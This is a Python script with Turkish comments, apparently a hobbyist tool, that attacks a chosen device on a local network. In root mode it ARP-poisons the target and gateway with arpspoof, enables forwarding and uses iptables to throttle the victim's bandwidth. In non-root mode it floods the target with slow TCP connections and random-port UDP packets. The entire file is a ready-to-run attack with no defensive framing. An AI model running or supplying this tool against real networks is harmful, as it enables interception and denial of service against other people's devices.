import os
import sys
import time
import socket
import random
import signal
import shutil
import threading
import subprocess

# ---------- Yardimcilar ----------

def temizle_ekran():
    os.system("clear" if os.name != "nt" else "cls")

def banner():
    print(r"""
    ╔══════════════════════════════════════════════╗
    ║           İnternet S1kicii                   ║
    ║   Abi Valla Ben Vurmadım Abiii               ║
    ╚══════════════════════════════════════════════╝
    """)

def root_mu():
    try:
        return os.geteuid() == 0
    except AttributeError:
        return False

def arac_var(tool):
    return shutil.which(tool) is not None

def mac_coz(ip):
    try:
        out = subprocess.check_output(["ip", "neigh", "show", ip],
                                      text=True, stderr=subprocess.DEVNULL)
        return out.split()[4]
    except Exception:
        return None

def ip_forwarding(ac):
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("1\n" if ac else "0\n")
    except Exception:
        pass

# ---------- Root modu ----------

class RootMod:
    def __init__(self, iface, gateway, hedef_ip):
        self.iface = iface
        self.gateway = gateway
        self.hedef = hedef_ip
        self.surecler = []

    def baslat(self, kbit=50):
        ip_forwarding(True)

        # Cift yonlu ARP zehirleme
        p1 = subprocess.Popen(
            ["arpspoof", "-i", self.iface, "-t", self.hedef, self.gateway],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        p2 = subprocess.Popen(
            ["arpspoof", "-i", self.iface, "-t", self.gateway, self.hedef],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        self.surecler += [p1, p2]

        # Bant genisligi kisitla
        limit = f"{kbit}/second"
        kurallar = [
            ["iptables", "-A", "FORWARD", "-s", self.hedef,
             "-m", "limit", "--limit", limit, "-j", "ACCEPT"],
            ["iptables", "-A", "FORWARD", "-s", self.hedef, "-j", "DROP"],
            ["iptables", "-A", "FORWARD", "-d", self.hedef,
             "-m", "limit", "--limit", limit, "-j", "ACCEPT"],
            ["iptables", "-A", "FORWARD", "-d", self.hedef, "-j", "DROP"],
        ]
        for k in kurallar:
            subprocess.run(k, check=False)

    def durdur(self):
        for p in self.surecler:
            try:
                p.terminate()
            except Exception:
                pass
        subprocess.run(["iptables", "-F", "FORWARD"], check=False)
        ip_forwarding(False)

# ---------- Rootsuz mod ----------

class FloodMod:
    def __init__(self, hedef_ip, portlar=(80, 443, 8080), isci_sayisi=64):
        self.hedef = hedef_ip
        self.portlar = portlar
        self.isci_sayisi = isci_sayisi
        self.durdu = threading.Event()
        self.threadler = []

    def _yavas_baglanti(self):
        # Her thread bir suru yarim acilmis baglanti tutar -> hedef stack dolar
        while not self.durdu.is_set():
            port = random.choice(self.portlar)
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((self.hedef, port))
                # Baglantiyi bilerek yavas besle, kapatma
                try:
                    s.send(b"GET / HTTP/1.1\r\nHost: x\r\n")
                except Exception:
                    pass
                time.sleep(random.uniform(3, 8))
                s.close()
            except Exception:
                time.sleep(0.3)

    def _udp_yagmur(self):
        while not self.durdu.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                for _ in range(64):
                    s.sendto(b"\x00" * 64, (self.hedef, random.randint(1, 65535)))
                s.close()
            except Exception:
                pass
            time.sleep(0.05)

    def baslat(self):
        for _ in range(self.isci_sayisi):
            t = threading.Thread(target=self._yavas_baglanti, daemon=True)
            t.start()
            self.threadler.append(t)
        for _ in range(8):
            t = threading.Thread(target=self._udp_yagmur, daemon=True)
            t.start()
            self.threadler.append(t)

    def durdur(self):
        self.durdu.set()
        for t in self.threadler:
            t.join(timeout=2)

# ---------- Ana akis ----------

def girdi_al():
    print("[?] Hedef bilgileri:\n")
    hedef_ip = input("    Hedef IP (orn. 192.168.1.50): ").strip()
    if not hedef_ip:
        print("[!] Hedef IP bos olamaz.")
        sys.exit(1)

    mod = "root" if root_mu() else "rootsuz"

    iface = gateway = hedef_mac = None
    if mod == "root":
        iface = input("    Arayuz (orn. eth0/wlan0): ").strip()
        gateway = input("    Gateway IP (router): ").strip()
        hedef_mac = input("    Hedef MAC (bos birak = otomatik): ").strip()
        if not hedef_mac:
            print(f"[*] {hedef_ip} icin MAC cozuluyor...")
            hedef_mac = mac_coz(hedef_ip)
            if not hedef_mac:
                print("[!] MAC bulunamadi. Once 'ping -c1 " + hedef_ip + "' dene.")
                sys.exit(1)
            print(f"[+] MAC: {hedef_mac}")

    kbit = 50
    if mod == "root":
        try:
            kbit = int(input("    Kisitlama (kbit/s, varsayilan 50): ") or 50)
        except ValueError:
            kbit = 50

    return mod, hedef_ip, iface, gateway, hedef_mac, kbit

def main():
    temizle_ekran()
    banner()

    mod, hedef_ip, iface, gateway, hedef_mac, kbit = girdi_al()

    print("\n[*] Saldiri ozeti:")
    print(f"    Mod       : {mod.upper()}")
    print(f"    Hedef IP  : {hedef_ip}")
    if mod == "root":
        print(f"    Arayuz    : {iface}")
        print(f"    Gateway   : {gateway}")
        print(f"    Hedef MAC : {hedef_mac}")
        print(f"    Kisitlama : {kbit} kbit/s")
    else:
        print("    Yontem    : TCP yorgunlugu + UDP yagmuru")

    if input("\n[?] Baslatilsin mi? (e/H): ").strip().lower() != "e":
        print("[*] Iptal edildi.")
        return

    # Root modu icin arac kontrolu
    if mod == "root":
        eksik = [t for t in ("arpspoof", "iptables", "ip") if not arac_var(t)]
        if eksik:
            print(f"[!] Eksik araclar: {', '.join(eksik)}")
            print("    Kur: sudo apt install dsniff iptables iproute2")
            print("[*] Rootsuz moda geciliyor...")
            mod = "rootsuz"

    motor = None
    if mod == "root":
        motor = RootMod(iface, gateway, hedef_ip)
        motor.baslat(kbit=kbit)
        print("[+] ARP zehirleme aktif, bant genisligi kisitlandi.")
    else:
        motor = FloodMod(hedef_ip)
        motor.baslat()
        print("[+] TCP/UDP yuku basladi.")

    print("[*] Durdurmak icin Ctrl+C.\n")

    durdur_sinyal = threading.Event()
    def _sigint(sig, frame):
        durdur_sinyal.set()
    signal.signal(signal.SIGINT, _sigint)

    try:
        while not durdur_sinyal.is_set():
            time.sleep(0.5)
    finally:
        print("\n[*] Temizleniyor...")
        motor.durdur()
        print("[+] Bitti. Ag normale dondu.")

if __name__ == "__main__":
    main()
